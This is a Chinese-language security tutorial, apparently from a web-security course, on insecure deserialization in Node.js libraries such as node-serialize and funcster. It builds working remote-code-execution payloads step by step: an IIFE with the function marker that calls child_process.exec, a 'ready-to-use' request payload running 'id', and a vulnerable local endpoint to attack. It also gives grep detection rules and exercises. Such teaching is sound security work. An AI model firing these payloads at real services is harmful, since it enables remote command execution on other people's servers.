反序列化
========================================

本节导学
----------------------------------------
学完这一节，你能说清 JavaScript "本来没有反序列化"这件事，能构造一个带函数标记的载荷让 Node 端起进程，并能判断一个项目里哪些库把 JSON 变成了代码。
前置知识：``eval`` 与 ``new Function`` 的执行语义、立即调用函数表达式、Node 模块系统（见 ``javascript/misc`` 与 ``javascript/vm``）。
工作中它出现在：审计把状态存成 JSON 的服务、审计仍在用 node-serialize / serialize-to-js / funcster 的老项目。

原理
----------------------------------------
``JSON.parse`` 只产出数据：键是字符串，值是数字、字符串、数组、对象，永远不会变成函数。危险来自一批"增强型"JSON 库——它们为了能序列化函数，把函数源码写进字符串，反序列化时再用求值把它还原。
类比：快递承诺"只看不拆"，可这家把包裹内容原样复制给你，包括一把钥匙；钥匙是代码，复制出来就能用。
因果链：库里存在求值路径 → 序列化格式把函数源码写进字符串 → 反序列化时该字符串被求值 → 攻击者只要让字符串以"调用"的形态结尾，代码就在求值瞬间执行。
两个细节决定成败：一是标记，node-serialize 用 ``_$$ND_FUNC$$_`` 前缀识别"这段是函数"；二是括号，``function(){}`` 只是表达式，``function(){}()`` 才是立即调用。

分类与判断
----------------------------------------
按库实现分，判据是"函数字符串怎么被还原"。
- 求值型：``eval`` 或 ``new Function`` 直接跑字符串，node-serialize 属此类
- 拼接型：把字符串拼进源码再整体求值，funcster 属此类
- 安全型：只走 ``JSON.parse``，不识别函数标记，天然不受影响
按数据来源分，判据是"外部输入有没有进 unserialize"。
- Cookie 与 Session：最常见，因为你以为它只是状态
- 消息队列与缓存：任务参数、RPC 载荷
- 文件与数据库字段：导入功能、插件配置
按可控粒度分，判据是"能不能插入函数标记"。
- 整串可控：直接整串替换，最容易
- 单字段可控：需要该字段恰好被当函数处理
- 完全不可控：转去找二次解析点，例如解析后的值被再丢进 ``eval``

前置知识速查
----------------------------------------
- ``eval("1+1")`` 返回 2；``eval("function(){}")`` 报语法错，因为它被当成缺名字的函数声明
- ``(function(){})`` 是合法表达式，``(function(){})()`` 立即执行
- ``new Function("return 1")()`` 返回 1，作用域是全局，不继承调用点的局部变量
- 起进程：``require("child_process").exec(CMD)``，``exec`` 走系统 shell
- ``JSON.stringify`` 会把函数丢掉，所以"能被序列化的函数"本身就是库的特殊能力

环境准备
----------------------------------------
- Node.js 18 以上，建目录后装库：``npm i node-serialize``
- 实验文件 ``ser.js``，命令只用无副作用的 ``echo``，不要直接删文件
- 对照库：``funcster`` 或 ``serialize-to-js``，用来看第二种实现形态
- 靶场：自己写一个三十行的接口，把 cookie 里的串交给 ``unserialize``，端口写 PORT

第一步：看库把函数写成了什么
----------------------------------------
::

    // ser.js
    const serialize = require("node-serialize");
    const y = {
      rce: function(){
        require("child_process").exec("echo NODE_SERIALIZE_PWNED", function(e, so){ console.log(so); });
      }
    };
    console.log(serialize.serialize(y));

应看到：输出形如 ``"rce":"_$$ND_FUNC$$_function(){ ... }"``。函数体被完整写进字符串，这就是"可执行数据"的形态。

第二步：直接反序列化，确认它不执行
----------------------------------------
::

    const obj = serialize.unserialize(serialize.serialize(y));
    console.log("返回类型:", typeof obj.rce);

应看到：``返回类型: function``，而进程没有打印 ``NODE_SERIALIZE_PWNED``。库只把字符串还原成函数对象，没人调用它。

第三步：补一个括号，让它自己调用
----------------------------------------
::

    const body = '_$$ND_FUNC$$_function(){require("child_process")'
               + '.exec("echo NODE_SERIALIZE_PWNED",function(e,so){console.log(so)})}';
    const payload = JSON.stringify({ rce: body + "()" });
    console.log("payload:", payload);
    serialize.unserialize(payload);

应看到：先打印整条 payload，紧接着打印 ``NODE_SERIALIZE_PWNED``。同一个库、同一段函数体，差别只在结尾的 ``()``。
成品载荷长这样，可以直接放进请求参数：

::

    {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id');}()"}

第四步：拼接型库的闭合思路
----------------------------------------
funcster 一类库的还原方式是把 entries 拼进源码：
::

    return "module.exports=(function(module,exports){return{" + entries + "};})();";

应看到：拼接点落在花括号内部。思路是闭合当前对象与函数、插入自己要执行的语句、再补回合法结构让整体可求值。
这属于手工构造，必须先拿到目标库的拼接模板，按模板对齐引号与括号，不能凭记忆拼。

第五步：把实验接成一条真实请求
----------------------------------------
::

    // server.js 片段，仅用于本地实验
    app.get("/p", (req, res) => {
      const obj = serialize.unserialize(req.query.data);
      res.json({ ok: !!obj });
    });

应看到：请求 ``http://TARGET:PORT/p?data=...`` 后，服务端控制台打印出命令结果。
注意 ``req.query.data`` 会被框架做一次 URL 解码，载荷要整段编码后再发，否则括号与引号会被截断。

第六步：写检测规则
----------------------------------------
::

    # 在代码库里找危险组合：函数标记 + 求值入口
    grep -rn '\$\$ND_FUNC\$\$' --include=*.js .
    grep -rn 'unserialize\|serialize-to-js\|funcster' --include=*.js .

应看到：命中处就是要人工确认的入口。命中库名不等于可利用，还要看它的输入是否可控。

验证与判读
----------------------------------------
- 成功标志：反序列化调用返回时命令已输出；或服务端日志里出现你指定的字符串。
- 失败先查三件事：库版本是否已移除求值路径、载荷引号是否被 JSON 转义破坏、``unserialize`` 是否被外层 try/catch 吞掉报错。
- 判读技巧：先用 ``echo`` 一类无害命令，确认执行后再换 ``CMD`` 占位符做真实动作。

常见坑
----------------------------------------
- 把 ``JSON.parse`` 当成漏洞：原生解析器不执行任何代码，两类库不能混为一谈。
- 忘了 ``()``：只还原不调用，实验看起来"没反应"，白白否定一条链。
- 引号层级错：JSON 里字符串本身要转义，手写很容易解析失败，用 ``JSON.stringify`` 拼最稳。
- 只测 cookie：请求体、请求头、队列消息同样是入口。
- 忽略版本：这类库多数已废弃或修复，先确认版本再谈利用。

练习
----------------------------------------
1. 把第三步的 ``rce`` 换成两层嵌套对象，验证深层的函数标记是否同样被还原。
2. 用 ``serialize-to-js`` 复现一遍，写出两者载荷格式的差异。
3. 给 ``unserialize`` 外面加"只允许字符串值"的校验，设计一条绕过思路并说明前提。
4. 写静态检测脚本，扫描目录下所有 ``.js`` 文件里的函数标记与求值 sink。
5. 把第五步改成 POST 加 JSON 体，说明这种入口在真实项目里为什么更常见。

小结
----------------------------------------
JS 原生的"序列化"只是数据搬运，漏洞全部来自库的额外能力：把函数源码当数据存，再用求值把它变回代码。判据只有两条——有没有函数标记，有没有求值点。

参考链接
----------------------------------------
- `Exploiting Node.js deserialization bug for RCE <https://opsecx.com/index.php/2017/02/08/exploiting-node-js-deserialization-bug-for-remote-code-execution/>`_
- `node-serialize（npm） <https://www.npmjs.com/package/node-serialize>`_
- `PayloadsAllTheThings <https://github.com/swisskyrepo/PayloadsAllTheThings>`_
